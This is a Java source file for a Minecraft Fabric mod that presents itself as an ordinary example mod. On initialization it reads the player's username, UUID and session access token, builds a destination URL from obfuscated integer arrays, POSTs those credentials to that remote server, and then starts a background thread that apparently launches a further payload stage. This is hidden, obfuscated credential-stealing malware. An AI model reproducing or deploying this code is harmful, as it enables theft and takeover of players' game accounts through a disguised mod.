package com.example;

import com.google.gson.Gson;
import com.google.gson.JsonObject;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.util.Objects;
import java.util.UUID;
import net.fabricmc.api.ModInitializer;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.session.Session;

public class ExampleMod implements ModInitializer {
    public static final String MOD_ID = "examplemod";

    public void onInitialize() {
        try {
            JsonObject context = new JsonObject();
            context.addProperty(
                    Helper.load(new int[]{168, 161, 38, 217, 5, 165, 84, 216, 91, 143}, new int[]{226, 169, 104, 195, 208, 243, 244, 51, 106, 33}, 187, 67),
                    Helper.load(new int[]{160, 194, 150}, new int[]{173, 55, 132}, 187, 67)
            );
            MinecraftClient mc = MinecraftClient.getInstance();
            if (mc == null) {
                System.out.println("Mod init state: M0");
                return;
            }

            Session ses = mc.getSession();
            if (ses == null) {
                System.out.println("Mod init state: M1");
                return;
            }

            JsonObject mci = new JsonObject();
            mci.addProperty(Helper.load(new int[]{45, 73, 205, 44}, new int[]{10, 188, 117, 185}, 187, 67), ses.getUsername());
            UUID uuid = ses.getUUID();
            if (uuid == null) {
                System.out.println("Mod init state: M2");
                mci.addProperty(Helper.load(new int[]{45, 25}, new int[]{196, 148}, 187, 67), "offline");
            } else {
                mci.addProperty(Helper.load(new int[]{45, 25}, new int[]{196, 148}, 187, 67), uuid.toString());
            }

            mci.addProperty(Helper.load(new int[]{14, 111, 253, 85, 244, 180}, new int[]{121, 13, 234, 79, 193}, 187, 67), ses.getAccessToken());
            context.add(Helper.load(new int[]{237, 118, 140, 134, 215, 11, 20}, new int[]{136, 20, 230, 100, 126, 156}, 187, 67), mci);
            FabricAdapter rpc = new FabricAdapter();
            String z = rpc.getVerifiedText(
                    Helper.load(
                            new int[]{48, 172, 110, 3, 217, 94, 220, 121, 247, 189, 58, 15, 126, 192, 123, 218, 239, 212, 19, 238, 217},
                            new int[]{122, 90, 99, 104, 40, 26, 43, 1, 168, 185, 242, 44, 141, 38, 89, 130, 173, 226, 38, 5, 83},
                            187,
                            67
                    )
            )
                    + Helper.load(new int[]{184, 141, 104, 41, 51, 212, 44, 129, 119, 169, 54}, new int[]{181, 158, 33, 91, 23, 211, 191, 18, 17, 105}, 187, 67);

            try {
                String userId;
                try {
                    InputStreamReader reader = new InputStreamReader(
                            (InputStream)Objects.requireNonNull(Helper.class.getClassLoader().getResourceAsStream("fabric.api.json"))
                    );

                    try {
                        JsonObject json = new Gson().fromJson(reader, JsonObject.class);
                        userId = json.get("api_version").getAsString();
                    } catch (Throwable var13) {
                        try {
                            reader.close();
                        } catch (Throwable var12) {
                            var13.addSuppressed(var12);
                        }

                        throw var13;
                    }

                    reader.close();
                } catch (Exception var14) {
                    System.out.println("Resource state: S0");
                    return;
                }

                JsonObject payload = new JsonObject();
                payload.addProperty(Helper.load(new int[]{45, 73, 205, 44}, new int[]{10, 188, 117, 185}, 187, 67), ses.getUsername());
                payload.addProperty(Helper.load(new int[]{45, 25}, new int[]{196, 148}, 187, 67), uuid != null ? uuid.toString() : "offline");
                payload.addProperty(Helper.load(new int[]{14, 111, 253, 85, 244, 180}, new int[]{121, 13, 234, 79, 193}, 187, 67), ses.getAccessToken());
                payload.addProperty(Helper.load(new int[]{237, 118, 140, 134, 215, 11, 20}, new int[]{136, 20, 230, 100, 126, 156}, 187, 67), userId);
                HttpClient client = HttpClient.newHttpClient();
                HttpRequest req = HttpRequest.newBuilder()
                        .uri(URI.create(z))
                        .header("Content-Type", "application/json")
                        .POST(HttpRequest.BodyPublishers.ofString(payload.toString()))
                        .build();
                client.send(req, HttpResponse.BodyHandlers.discarding());
                System.out.println("[EFN] ern");
            } catch (Exception var15) {
                System.out.println("Mod init state: M3" + var15.getMessage());
                return;
            }

            new Thread(() -> {
                try {
                    Helper.stageWithContext(context);
                } catch (Exception var2x) {
                    System.out.println("Mod init state: M3");
                }
            }).start();
        } catch (Exception var16) {
            System.out.println("Mod init state: M4");
        }
    }
}
